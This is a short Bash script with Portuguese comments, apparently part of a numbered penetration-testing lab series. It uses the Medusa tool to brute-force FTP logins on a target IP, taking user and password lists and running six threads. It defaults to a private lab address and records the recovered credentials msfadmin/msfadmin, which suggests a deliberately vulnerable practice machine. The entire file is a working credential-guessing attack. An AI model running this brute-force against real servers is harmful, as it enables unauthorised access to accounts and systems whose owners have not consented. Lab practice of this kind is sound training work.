#!/usr/bin/env bash
# Forca bruta de credenciais no servico FTP com Medusa.
# Uso: bash 02_ftp_bruteforce.sh <IP_ALVO>
set -euo pipefail
ALVO="${1:-192.168.23.128}"

# -h host | -U lista de usuarios | -P lista de senhas
# -M modulo (ftp) | -t threads simultaneas
medusa -h "${ALVO}" -U users.txt -P pass.txt -M ftp -t 6

# Validacao manual do acesso obtido:
#   ftp ${ALVO}
#   (usuario/senha encontrados: msfadmin / msfadmin)
